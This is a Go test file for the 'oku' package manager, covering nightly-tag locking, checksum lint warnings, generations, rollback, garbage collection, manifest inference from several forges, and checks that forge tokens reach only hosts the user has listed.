func TestB108SyncFailsOnceTheLockedMovingTagMoved(t *testing.T) {
	m := newMachine(t)
	server := newNightlyServer(t)
	m.opts.GitHubAPI = server.URL + "/api"
	server.publish(t, m, nightlyCommitA, "monday")

	_, err := m.run(t, "", "add", server.manifest(t, m))
	must(t, err)

	server.publish(t, m, nightlyCommitB, "tuesday")
	server.hits = 0

	_, err = m.run(t, "", "sync")
	must(t, err)

	if server.hits != 0 {
		t.Fatalf("sync asked upstream %d times with the store path present", server.hits)
	}

	must(t, removeAll(m.data))

	// The digest pinned in the lock would stop the newer build too, so the error
	// must say that the tag moved.
	_, err = m.run(t, "", "sync")
	if err == nil || !strings.Contains(err.Error(), "moved the tag nightly") ||
		!strings.Contains(err.Error(), "oku update tool") {
		t.Fatalf("want sync to fail, say the tag moved and name oku update tool, got %v", err)
	}

	if _, err := os.Lstat(m.profile("bin", "tool")); err == nil {
		t.Fatal("sync installed a newer build under the locked version")
	}
}

func TestB109AMovingTagPinFailsWhenUpstreamIsElsewhere(t *testing.T) {
	m := newMachine(t)
	server := newNightlyServer(t)
	m.opts.GitHubAPI = server.URL + "/api"
	server.publish(t, m, nightlyCommitB, "tuesday")

	_, err := m.run(t, "", "add", server.manifest(t, m)+"@2026.09.20-aaaaaaa")
	if err == nil || !strings.Contains(err.Error(), "2026.09.20-bbbbbbb") {
		t.Fatalf("want the pin to fail and name the version upstream is at, got %v", err)
	}
}

func TestB110LintAndBumpRefuseAMisplacedTag(t *testing.T) {
	m := newMachine(t)

	cases := map[string]string{
		"from = \"git-tags\"\nrepo = \"https://example.com/tool\"\ntag = \"nightly\"":                "github-releases",
		"value = \"1.0.0\"\ntag = \"nightly\"":                                                       "github-releases",
		"from = \"github-releases\"\nrepo = \"owner/tool\"\nstrip_prefix = \"v\"\ntag = \"nightly\"": "strip_prefix",
	}

	path := filepath.Join(m.fixtures, "tool.toml")

	url := "https://example.com/tool.tar.gz"

	write := func(version string) {
		must(t, os.WriteFile(path, []byte(
			"[package]\nname = \"tool\"\ndescription = \"a tool\"\n[version]\n"+version+
				"\n[[artifact]]\nurl = \""+url+"\"\nbin = [\"tool\"]\n",
		), 0o644))
	}

	for version, want := range cases {
		write(version)

		out, err := m.run(t, "", "manifest", "lint", path)
		if err == nil || !strings.Contains(out, want) {
			t.Errorf("lint accepted %q, or did not say %q: %v\n%s", version, want, err, out)
		}
	}

	moving := "from = \"github-releases\"\nrepo = \"owner/tool\"\ntag = \"nightly\""
	write(moving)

	out, err := m.run(t, "", "manifest", "lint", path)
	if err != nil || !strings.Contains(out, "trust the first download") {
		t.Errorf("lint did not warn about a url GitHub reports no sha256 for: %v\n%s", err, out)
	}

	url = "https://github.com/owner/tool/releases/download/{{tag}}/tool.tar.gz"
	write(moving)

	out, err = m.run(t, "", "manifest", "lint", path)
	if err != nil || strings.Contains(out, "warning") {
		t.Errorf("lint warned about a download GitHub reports a sha256 for: %v\n%s", err, out)
	}

	// Asking upstream would fail too, so only the words show that bump refused.
	if _, err := m.run(t, "", "manifest", "bump", path); err == nil ||
		!strings.Contains(err.Error(), "nothing to bump") {
		t.Fatalf("bump did not refuse a manifest that follows a moving tag: %v", err)
	}
}

func TestB213LintWarnsAboutEveryArtifactWithoutAChecksum(t *testing.T) {
	m := newMachine(t)

	path := filepath.Join(m.fixtures, "tool.toml")
	must(t, os.WriteFile(path, []byte(`[package]
name = "tool"
description = "a tool"
[version]
value = "1.0.0"
[[artifact]]
match = { os = "linux" }
url = "https://example.com/tool-linux.tar.gz"
bin = ["tool"]
[[artifact]]
match = { os = "darwin" }
url = "https://example.com/tool-darwin.tar.gz"
bin = ["tool"]
[[artifact]]
match = { os = "windows" }
url = "https://example.com/tool-windows.zip"
sha256 = "`+strings.Repeat("a", 64)+`"
bin = ["tool.exe"]
`), 0o644))

	out, err := m.run(t, "", "manifest", "lint", path)
	if err != nil {
		t.Fatalf("lint: %v\n%s", err, out)
	}

	for _, want := range []string{
		"artifact[0]: no sha256 or sha256_url", "artifact[1]: no sha256 or sha256_url",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("lint did not warn %q:\n%s", want, out)
		}
	}

	if strings.Contains(out, "artifact[2]") {
		t.Errorf("lint warned about an artifact with sha256:\n%s", out)
	}
}

func TestB22EveryChangeIsAGenerationAndRollbackRestoresOne(t *testing.T) {
	m := newMachine(t)
	server := newReleaseServer(t, "v1.0.0")
	m.opts.GitHubAPI = server.URL + "/api"

	ref := m.discoveredManifest(t, "1.0.0", "1.1.0")

	_, err := m.run(t, "", "add", ref)
	must(t, err)

	server.tags = append(server.tags, "v1.1.0")

	_, err = m.run(t, "", "update")
	must(t, err)

	out, err := m.run(t, "", "generations")
	must(t, err)

	if !strings.Contains(out, "  1") || !strings.Contains(out, "* 2") ||
		!strings.Contains(out, "+ tool 1.0.0") || !strings.Contains(out, "tool 1.0.0 -> 1.1.0") {
		t.Fatalf("generations after add and update:\n%s", out)
	}

	_, err = m.run(t, "", "rollback")
	must(t, err)

	if got := m.toolOutput(t); got != "1.0.0" {
		t.Fatalf("rollback left tool at %s", got)
	}

	// The lock went back too, so sync does not undo the rollback.
	out, err = m.run(t, "", "sync")
	must(t, err)

	if got := m.toolOutput(t); got != "1.0.0" || !strings.Contains(out, "already in sync") {
		t.Fatalf("sync after rollback moved tool to %s:\n%s", got, out)
	}

	_, err = m.run(t, "", "rollback", "2")
	must(t, err)

	if got := m.toolOutput(t); got != "1.1.0" {
		t.Fatalf("rollback 2 left tool at %s", got)
	}

	if _, err := m.run(t, "", "rollback", "99"); err == nil {
		t.Fatal("rolling back to a generation that does not exist succeeded")
	}

	_, err = m.run(t, "", "rollback", "1")
	must(t, err)

	if _, err := m.run(t, "", "rollback"); err == nil {
		t.Fatal("rolling back from the oldest generation succeeded")
	}
}

func TestB22APlainRollbackUndoesTheChangeAfterAFork(t *testing.T) {
	m := newMachine(t)

	// Generation 3 replaced 1, so 2 belongs to the line the rollback left.
	for _, args := range [][]string{
		{"add", m.namedManifest(t, "one", "one", "one")},
		{"add", m.namedManifest(t, "two", "two", "two")},
		{"rollback"},
		{"add", m.namedManifest(t, "three", "three", "three")},
	} {
		_, err := m.run(t, "", args...)
		must(t, err)
	}

	out, err := m.run(t, "", "rollback")
	must(t, err)

	if !strings.Contains(out, "generation 1 is active") || exists(m.profile("bin", "two")) ||
		exists(m.profile("bin", "three")) || !exists(m.profile("bin", "one")) {
		t.Fatalf("want rollback to undo the add of three and go to generation 1:\n%s", out)
	}
}

func TestB23GCDeletesOnlyStorePathsNoGenerationUses(t *testing.T) {
	m := newMachine(t)
	keep := m.namedManifest(t, "keep", "keep", "keep")
	gone := m.namedManifest(t, "gone", "gone", "gone")

	for _, args := range [][]string{{"add", keep}, {"add", gone}, {"remove", "gone"}} {
		_, err := m.run(t, "", args...)
		must(t, err)
	}

	before := m.storeEntries(t)

	out, err := m.run(t, "", "gc")
	must(t, err)

	if got := m.storeEntries(t); !slices.Equal(got, before) {
		t.Fatalf("gc deleted a path that generation 2 still uses: %v\n%s", got, out)
	}

	out, err = m.run(t, "", "gc", "--keep", "1", "--dry-run")
	must(t, err)

	if got := m.storeEntries(
		t,
	); !slices.Equal(got, before) ||
		!strings.Contains(out, "would remove gone-") {
		t.Fatalf("dry run changed the store or did not name gone: %v\n%s", got, out)
	}

	_, err = m.run(t, "", "gc", "--keep", "1")
	must(t, err)

	got := m.storeEntries(t)
	if len(got) != 1 || !strings.HasPrefix(got[0], "keep-") {
		t.Fatalf("store after gc --keep 1 holds %v, want only keep", got)
	}

	if _, err := exec.Command(m.profile("bin", "keep")).Output(); err != nil {
		t.Fatalf("keep no longer runs: %v", err)
	}

	for _, path := range []string{
		filepath.Join(m.config, "oku.toml"),
		filepath.Join(m.config, "oku.lock"),
		filepath.Join(m.cache, "downloads"),
	} {
		if !exists(path) {
			t.Fatalf("gc deleted %s", path)
		}
	}

	// After a rollback the active generation is not the newest, and --keep
	// keeps it too.
	for _, args := range [][]string{{"add", gone}, {"rollback"}, {"gc", "--keep", "1"}} {
		_, err := m.run(t, "", args...)
		must(t, err)
	}

	if _, err := exec.Command(m.profile("bin", "keep")).Output(); err != nil {
		t.Fatalf("gc --keep 1 deleted the active generation, keep no longer runs: %v", err)
	}
}

// inferServer fakes a GitHub repo owner/tool that has releases and no manifest.
// assets maps an asset name to the local file that holds it.
func inferServer(t *testing.T, m *machine, assets map[string]string) {
	t.Helper()

	inferServerFor(t, m, "owner/tool", assets)
}

// inferServerFor fakes the GitHub repo that inferServer does, under another name.
func inferServerFor(t *testing.T, m *machine, repo string, assets map[string]string) {
	t.Helper()

	var items []string
	for name, file := range assets {
		// GitHub reports the size of each asset, and inference compares them.
		size := int64(0)
		if info, err := os.Stat(file); err == nil {
			size = info.Size()
		}

		items = append(items, fmt.Sprintf(
			`{"name": %q, "browser_download_url": "file://%s", "size": %d}`, name, file, size,
		))
	}

	latest := `{"tag_name": "v1.4.0", "assets": [` + strings.Join(items, ",") + `]}`
	nightly := `{"tag_name": "nightly", "target_commitish": "7777777aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa",` +
		` "assets": [` + strings.Join(
		items,
		",",
	) + `]}`

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch strings.TrimPrefix(r.URL.Path, "/api/repos/"+repo) {
		case "/commits/HEAD":
			_, _ = w.Write([]byte("5555555555555555555555555555555555555555"))
		case "/releases/latest":
			_, _ = w.Write([]byte(latest))
		case "/releases/tags/nightly":
			_, _ = w.Write([]byte(nightly))
		case "/releases/tags/v1.3.0":
			_, _ = w.Write([]byte(strings.Replace(latest, "v1.4.0", "v1.3.0", 1)))
		case "/releases":
			_, _ = w.Write([]byte(`[{"tag_name": "v1.4.0"}]`))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(server.Close)

	m.opts.GitHubAPI = server.URL + "/api"
	m.opts.GitHubRaw = server.URL + "/raw"
}

// hostAssetName names a release asset the way upstream projects do for the
// machine that runs the test.
func hostAssetName() string {
	host := platform.Host()
	arch := map[string]string{"amd64": "x86_64", "arm64": "aarch64"}[host.Arch]
	os := map[string]string{"darwin": "apple-darwin", "linux": "unknown-linux-musl"}[host.OS]

	return "tool-v1.4.0-" + arch + "-" + os + ".tar.gz"
}

func TestB25AddInfersAManifestForARepoWithoutOne(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, strings.TrimSuffix(hostAssetName(), ".tar.gz"), map[string]string{
		"tool-1.4.0/tool":       "#!/bin/sh\necho inferred\n",
		"tool-1.4.0/doc/tool.1": ".TH",
	})

	inferServer(t, &m, map[string]string{
		hostAssetName():                 archive,
		"tool-v1.4.0-riscv64-plan9.zip": archive,
		"tool-v1.4.0.deb":               archive,
	})

	out, err := m.run(t, "", "add", "github:owner/tool", "--verbose")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	for _, want := range []string{
		"has no manifest", `from = "github-releases"`, `strip_prefix = "v"`,
		"tool-{{tag}}-", "strip = 1", `bin = ["tool"]`, `man = ["doc/tool.1"]`,
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("add did not print the inferred manifest, missing %q:\n%s", want, out)
		}
	}

	if got := m.toolOutput(t); got != "inferred" {
		t.Fatalf("tool printed %q", got)
	}

	locked, err := os.ReadFile(filepath.Join(m.config, "oku.lock"))
	must(t, err)

	if !strings.Contains(string(locked), "inferred = true") {
		t.Fatalf("oku.lock does not mark the package inferred:\n%s", locked)
	}

	// A new machine installs from the manifest text in the lock.
	must(t, removeAll(m.data))

	out, err = m.run(t, "", "sync")
	if err != nil || strings.Contains(out, "has no manifest") {
		t.Fatalf("sync inferred again or failed: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "inferred" {
		t.Fatalf("tool printed %q after sync", got)
	}
}

func TestB26InferenceWithoutAHostAssetListsWhatItSaw(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, "release", map[string]string{"tool": script})

	inferServer(t, &m, map[string]string{
		"tool-v1.4.0-riscv64-plan9.tar.gz": archive,
		"tool-v1.4.0.vsix":                 archive,
	})

	_, err := m.run(t, "", "add", "github:owner/tool", "--verbose")
	if err == nil {
		t.Fatal("add succeeded without an asset for this machine")
	}

	for _, want := range []string{platform.Host().String(), "tool-v1.4.0-riscv64-plan9.tar.gz", "tool-v1.4.0.vsix"} {
		if !strings.Contains(err.Error(), want) {
			t.Fatalf("error lacks %q: %v", want, err)
		}
	}
}

func TestB25AddKeepsTheInferredManifestForVerbose(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, strings.TrimSuffix(hostAssetName(), ".tar.gz"), map[string]string{
		"tool-1.4.0/tool": "#!/bin/sh\necho inferred\n",
	})

	inferServer(t, &m, map[string]string{hostAssetName(): archive})

	out, err := m.run(t, "", "add", "github:owner/tool")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if !strings.Contains(out, "has no manifest") || strings.Contains(out, "from = ") {
		t.Fatalf("add should say it inferred a manifest and not print it:\n%s", out)
	}
}

func TestB27ManifestInitWritesTheInferredManifest(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, "release", map[string]string{"tool": script})

	// A manifest covers every platform, so the test checks the x86_64 and aarch64
	// spellings whatever the host is.
	inferServer(t, &m, map[string]string{
		hostAssetName():                           archive,
		"tool-v1.4.0-x86_64-pc-windows-msvc.zip":  archive,
		"tool-v1.4.0-aarch64-pc-windows-msvc.zip": archive,
	})

	target := filepath.Join(m.fixtures, "oku.pkg.toml")

	_, err := m.run(t, "", "manifest", "init", "--from", "owner/tool", "-o", target)
	must(t, err)

	written, err := os.ReadFile(target)
	must(t, err)

	for _, arch := range []string{"amd64", "arm64"} {
		match := fmt.Sprintf(`match = { os = "windows", arch = %q }`, arch)
		if !strings.Contains(string(written), match) {
			t.Fatalf("the manifest has no artifact for windows %s:\n%s", arch, written)
		}
	}

	if _, err := m.run(t, "", "add", target); err != nil {
		t.Fatalf("the written manifest does not install: %v", err)
	}

	if got := m.toolOutput(t); got != "hello from tool" {
		t.Fatalf("tool printed %q", got)
	}

	if _, err := m.run(
		t,
		"",
		"manifest",
		"init",
		"--from",
		"owner/tool",
		"-o",
		target,
	); err == nil {
		t.Fatal("manifest init replaced an existing file without --force")
	}
}

// rewriteHost sends requests for one host to a test server.
type rewriteHost struct {
	host   string
	server *url.URL
}

func (rw rewriteHost) RoundTrip(req *http.Request) (*http.Response, error) {
	if req.URL.Host == rw.host {
		req = req.Clone(req.Context())
		req.URL.Scheme, req.URL.Host = rw.server.Scheme, rw.server.Host
	}

	return http.DefaultTransport.RoundTrip(req)
}

func TestB114AddReadsAGitHubEnterpriseHostFromTheRef(t *testing.T) {
	m := newMachine(t)
	manifest, err := os.ReadFile(
		m.manifest(t, "tool", map[string]string{"tool": script}, `bin = ["tool"]`),
	)
	must(t, err)

	t.Setenv("GITHUB_TOKEN", "for-github-com")
	t.Setenv("GH_ENTERPRISE_TOKEN", "for-the-server")

	// gh prints GH_ENTERPRISE_TOKEN for any host but github.com.
	gh := filepath.Join(m.fixtures, "gh-bin")
	must(t, os.MkdirAll(gh, 0o755))
	must(t, os.WriteFile(filepath.Join(gh, "gh"), []byte("#!/bin/sh\necho \"$GH_ENTERPRISE_TOKEN\"\n"), 0o755))
	t.Setenv("PATH", gh+string(os.PathListSeparator)+os.Getenv("PATH"))

	var (
		tokens []string
		mu     sync.Mutex
	)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		tokens = append(tokens, r.Header.Get("Authorization"))
		mu.Unlock()

		switch r.URL.Path {
		case "/api/v3/repos/owner/tool/commits/HEAD":
			_, _ = w.Write([]byte("5555555555555555555555555555555555555555"))
		case "/api/v3/repos/owner/tool/contents/oku.pkg.toml":
			_, _ = w.Write(manifest)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(server.Close)

	target, err := url.Parse(server.URL)
	must(t, err)

	client := http.DefaultClient.Transport
	http.DefaultClient.Transport = rewriteHost{host: "ghe.example.com", server: target}

	t.Cleanup(func() { http.DefaultClient.Transport = client })

	// A host the user did not list gets no token, from the variable or from gh.
	out, err := m.run(t, "", "add", "github:ghe.example.com/owner/tool")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if slices.ContainsFunc(tokens, func(token string) bool { return token != "" }) {
		t.Fatalf("a host the user did not list got the tokens %q", tokens)
	}

	_, err = m.run(t, "", "remove", "tool")
	must(t, err)

	must(t, os.WriteFile(filepath.Join(m.config, "config.toml"),
		[]byte("[forge.hosts]\n\"ghe.example.com\" = \"github\"\n"), 0o644))

	tokens = nil

	out, err = m.run(t, "", "add", "github:ghe.example.com/owner/tool")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "hello from tool" {
		t.Fatalf("tool printed %q", got)
	}

	for _, token := range tokens {
		if token != "Bearer for-the-server" {
			t.Fatalf("the server got the token %q", token)
		}
	}

	list, err := os.ReadFile(filepath.Join(m.config, "oku.toml"))
	must(t, err)

	if !strings.Contains(string(list), "github:ghe.example.com/owner/tool") {
		t.Fatalf("oku.toml lacks the ref with its host:\n%s", list)
	}
}

func TestB418AForgeTokenGoesOnlyToAHostTheUserListed(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, "release", map[string]string{"tool": script})

	t.Setenv("GITEA_TOKEN", "for-my-gitea")

	release := fmt.Sprintf(
		`{"tag_name": "v1.4.0", "assets": [{"name": %q, "browser_download_url": "file://%s"}]}`,
		hostAssetName(), archive,
	)

	var (
		tokens []string
		mu     sync.Mutex
	)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		tokens = append(tokens, r.Header.Get("Authorization"))
		mu.Unlock()

		switch r.URL.Path {
		case "/api/v1/repos/owner/tool/commits":
			_, _ = w.Write([]byte(`[{"sha": "5555555555555555555555555555555555555555"}]`))
		case "/api/v1/repos/owner/tool/releases/latest":
			_, _ = w.Write([]byte(release))
		case "/api/v1/repos/owner/tool/releases":
			_, _ = w.Write([]byte("[" + release + "]"))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(server.Close)

	target, err := url.Parse(server.URL)
	must(t, err)

	client := http.DefaultClient.Transport
	http.DefaultClient.Transport = rewriteHost{host: "git.example.com", server: target}

	t.Cleanup(func() { http.DefaultClient.Transport = client })

	// A manifest or a ref names the host, so it gets no token of the user's.
	if out, err := m.run(t, "", "add", "gitea:git.example.com/owner/tool"); err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	for _, token := range tokens {
		if token != "" {
			t.Fatalf("a host the user did not list got the token %q", token)
		}
	}

	must(t, os.MkdirAll(m.config, 0o755))
	must(t, os.WriteFile(filepath.Join(m.config, "config.toml"),
		[]byte("[forge.hosts]\n\"git.example.com\" = \"gitea\"\n"), 0o644))

	tokens = nil

	if out, err := m.run(t, "", "update"); err != nil {
		t.Fatalf("update: %v\n%s", err, out)
	}

	if !slices.Contains(tokens, "token for-my-gitea") {
		t.Fatalf("the listed host got %q, want its token", tokens)
	}
}

func TestB115AddInfersFromACodebergRepoAndUpdateListsItsReleases(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, "release", map[string]string{"tool": script})

	t.Setenv("GITHUB_TOKEN", "for-github-com")
	t.Setenv("CODEBERG_TOKEN", "for-codeberg")

	release := fmt.Sprintf(
		`{"tag_name": "v1.4.0", "assets": [{"name": %q, "browser_download_url": "file://%s"}]}`,
		hostAssetName(), archive,
	)

	var (
		tokens []string
		mu     sync.Mutex
	)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		tokens = append(tokens, r.Header.Get("Authorization"))
		mu.Unlock()

		switch r.URL.Path {
		case "/api/v1/repos/owner/tool/commits":
			_, _ = w.Write([]byte(`[{"sha": "5555555555555555555555555555555555555555"}]`))
		case "/api/v1/repos/owner/tool/releases/latest":
			_, _ = w.Write([]byte(release))
		case "/api/v1/repos/owner/tool/releases":
			_, _ = w.Write([]byte("[" + release + "]"))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(server.Close)

	target, err := url.Parse(server.URL)
	must(t, err)

	client := http.DefaultClient.Transport
	http.DefaultClient.Transport = rewriteHost{host: "codeberg.org", server: target}

	t.Cleanup(func() { http.DefaultClient.Transport = client })

	out, err := m.run(t, "", "add", "codeberg:owner/tool", "--verbose")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	for _, want := range []string{
		`from = "gitea-releases"`, `repo = "codeberg.org/owner/tool"`,
		`homepage = "https://codeberg.org/owner/tool"`,
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("the inferred manifest lacks %q:\n%s", want, out)
		}
	}

	if got := m.toolOutput(t); got != "hello from tool" {
		t.Fatalf("tool printed %q", got)
	}

	if out, err = m.run(t, "", "update"); err != nil {
		t.Fatalf("update: %v\n%s", err, out)
	}

	for _, token := range tokens {
		if token != "token for-codeberg" {
			t.Fatalf("codeberg.org got the token %q", token)
		}
	}
}

func TestB426AGitLabReleaseDatedInThePastCountsFromWhenItWasMade(t *testing.T) {
	var release string

	const project = "/api/v4/projects/owner%2Ftool"

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.EscapedPath() {
		case project + "/repository/commits/HEAD":
			_, _ = w.Write([]byte(`{"id": "5555555555555555555555555555555555555555"}`))
		case project + "/releases/permalink/latest":
			_, _ = w.Write([]byte(release))
		case project + "/releases":
			_, _ = w.Write([]byte("[" + release + "]"))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(server.Close)

	target, err := url.Parse(server.URL)
	must(t, err)

	client := http.DefaultClient.Transport
	http.DefaultClient.Transport = rewriteHost{host: "gitlab.com", server: target}

	t.Cleanup(func() { http.DefaultClient.Transport = client })

	// Whoever makes a release on GitLab sets released_at, even to a month ago.
	// created_at is when the server made it. A release made a month ago that
	// comes out today is new as well.
	monthAgo, today := time.Now().AddDate(0, -1, 0), time.Now()

	for _, dates := range [][2]time.Time{{monthAgo, today}, {today, monthAgo}} {
		// A fresh machine has nothing cached from the case before.
		m := newMachine(t)
		archive, _ := m.archive(t, "release", map[string]string{"tool": script})

		release = fmt.Sprintf(
			`{"tag_name": "v1.4.0", "commit": {"id": "5555555555555555555555555555555555555555"},`+
				` "released_at": %q, "created_at": %q,`+
				` "assets": {"links": [{"name": %q, "direct_asset_url": "file://%s"}]}}`,
			dates[0].Format(time.RFC3339), dates[1].Format(time.RFC3339), hostAssetName(), archive,
		)

		if out, err := m.run(t, "", "add", "gitlab:owner/tool"); err == nil ||
			!strings.Contains(err.Error(), "release age") {
			t.Fatalf("a release with released_at %s and created_at %s should wait for the minimum "+
				"release age, got %v:\n%s", dates[0].Format(time.DateOnly), dates[1].Format(time.DateOnly), err, out)
		}
	}
}

func TestB116AddInfersFromAGitLabProjectInASubgroup(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, "release", map[string]string{"tool": script})

	t.Setenv("GITLAB_TOKEN", "for-gitlab-com")

	release := fmt.Sprintf(
		`{"tag_name": "v1.4.0", "commit": {"id": "5555555555555555555555555555555555555555"},`+
			` "assets": {"links": [{"name": %q, "url": "file:///encoded", "direct_asset_url": "file://%s"}]}}`,
		hostAssetName(), archive,
	)

	var (
		tokens []string
		mu     sync.Mutex
	)

	const project = "/api/v4/projects/group%2Fsub%2Ftool"

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		mu.Lock()
		tokens = append(tokens, r.Header.Get("Authorization"))
		mu.Unlock()

		switch r.URL.EscapedPath() {
		case project + "/repository/commits/HEAD":
			_, _ = w.Write([]byte(`{"id": "5555555555555555555555555555555555555555"}`))
		case project + "/releases/permalink/latest":
			_, _ = w.Write([]byte(release))
		case project + "/releases":
			_, _ = w.Write([]byte("[" + release + "]"))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(server.Close)

	target, err := url.Parse(server.URL)
	must(t, err)

	client := http.DefaultClient.Transport
	http.DefaultClient.Transport = rewriteHost{host: "gitlab.com", server: target}

	t.Cleanup(func() { http.DefaultClient.Transport = client })

	out, err := m.run(t, "", "add", "gitlab:group/sub/tool", "--verbose")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	for _, want := range []string{
		`from = "gitlab-releases"`, `repo = "group/sub/tool"`,
		`homepage = "https://gitlab.com/group/sub/tool"`,
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("the inferred manifest lacks %q:\n%s", want, out)
		}
	}

	if got := m.toolOutput(t); got != "hello from tool" {
		t.Fatalf("tool printed %q", got)
	}

	if out, err = m.run(t, "", "update"); err != nil {
		t.Fatalf("update: %v\n%s", err, out)
	}

	for _, token := range tokens {
		if token != "Bearer for-gitlab-com" {
			t.Fatalf("gitlab.com got the token %q", token)
		}
	}
}

func TestSyncAfterAStoppedRunReusesItsDownloads(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, strings.TrimSuffix(hostAssetName(), ".tar.gz"), map[string]string{
		"tool-1.4.0/tool": "#!/bin/sh\necho inferred\n",
	})

	inferServer(t, &m, map[string]string{hostAssetName(): archive})

	out, err := m.run(t, "", "add", "github:owner/tool")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	// A run that stops early has written no lock and may have no store path.
	must(t, os.Remove(filepath.Join(m.config, "oku.lock")))
	must(t, removeAll(m.data))

	out, err = m.run(t, "", "sync")
	if err != nil || strings.Contains(out, "downloading") {
		t.Fatalf("sync downloaded again or failed: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "inferred" {
		t.Fatalf("tool printed %q", got)
	}
}

func TestB117AddTakesAURLThatIsTheDownloadItself(t *testing.T) {
	m := newMachine(t)
	archive, _ := m.archive(t, "release", map[string]string{
		"tool-1.4.0/tool": "#!/bin/sh\necho from a url\n",
	})
	manifest := m.manifest(t, "other", map[string]string{"other": script}, `bin = ["other"]`)

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/dl/tool-v1.4.0-linux-amd64.tar.gz":
			http.ServeFile(w, r, archive)
		case "/manifest-without-an-ending":
			http.ServeFile(w, r, manifest)
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(server.Close)

	out, err := m.run(t, "", "add", server.URL+"/dl/tool-v1.4.0-linux-amd64.tar.gz", "--verbose")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	for _, want := range []string{
		"is a download", `name = "tool"`, `value = "1.4.0"`, "strip = 1", `bin = ["tool"]`,
		"added tool 1.4.0", "trusted this download",
	} {
		if !strings.Contains(out, want) {
			t.Fatalf("add output lacks %q:\n%s", want, out)
		}
	}

	if got := m.toolOutput(t); got != "from a url" {
		t.Fatalf("tool printed %q", got)
	}

	// A URL that holds a manifest stays a manifest, whatever its name.
	out, err = m.run(t, "", "add", server.URL+"/manifest-without-an-ending")
	if err != nil || !strings.Contains(out, "added other 1.2.3") {
		t.Fatalf("add of a manifest URL: %v\n%s", err, out)
	}

	_, err = m.run(t, "", "add", server.URL+"/dl/missing.tar.gz")
	if err == nil || !strings.Contains(err.Error(), "not found") {
		t.Fatalf("want a missing URL to fail as not found, got %v", err)
	}
}

func TestB113AddAtAVersionInfersFromThatVersionsRelease(t *testing.T) {
	m := newMachine(t)
	host := platform.Host()

	// The older release names its files another way than the newest one does.
	older, _ := m.archive(t, "older", map[string]string{"tool": "#!/bin/sh\necho 1.3.0\n"})
	newest, _ := m.archive(t, "newest", map[string]string{"tool": "#!/bin/sh\necho 1.4.0\n"})
	olderName := "tool_1.3.0_" + host.OS + "_" + host.Arch + ".tar.gz"

	release := func(tag, name, file string) string {
		return fmt.Sprintf(
			`{"tag_name": %q, "assets": [{"name": %q, "browser_download_url": "file://%s"}]}`,
			tag, name, file,
		)
	}

	server := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/api/repos/owner/tool/commits/HEAD":
			_, _ = w.Write([]byte("5555555555555555555555555555555555555555"))
		case "/api/repos/owner/tool/releases/latest":
			_, _ = w.Write([]byte(release("v1.4.0", hostAssetName(), newest)))
		case "/api/repos/owner/tool/releases/tags/v1.3.0":
			_, _ = w.Write([]byte(release("v1.3.0", olderName, older)))
		case "/api/repos/owner/tool/releases":
			_, _ = w.Write([]byte(`[{"tag_name": "v1.4.0"}, {"tag_name": "v1.3.0"}]`))
		default:
			http.NotFound(w, r)
		}
	}))
	t.Cleanup(server.Close)

	m.opts.GitHubAPI = server.URL + "/api"
	m.opts.GitHubRaw = server.URL + "/raw"

	out, err := m.run(t, "", "add", "github:owner/tool@1.3.0")
	if err != nil {
		t.Fatalf("add: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "1.3.0" {
		t.Fatalf("add @1.3.0 installed %q, want the file of the 1.3.0 release", got)
	}

	// A prefix (B265) infers from the release it picks, not from the newest.
	out, err = m.run(t, "", "add", "github:owner/tool@1.3")
	if err != nil {
		t.Fatalf("add @1.3: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "1.3.0" {
		t.Fatalf("add @1.3 installed %q, want the file of the 1.3.0 release", got)
	}

	// The version may be the tag itself (B608).
	out, err = m.run(t, "", "add", "github:owner/tool@v1.3.0")
	if err != nil {
		t.Fatalf("add @v1.3.0: %v\n%s", err, out)
	}

	if got := m.toolOutput(t); got != "1.3.0" {
		t.Fatalf("add @v1.3.0 installed %q, want the file of the 1.3.0 release", got)
	}
}

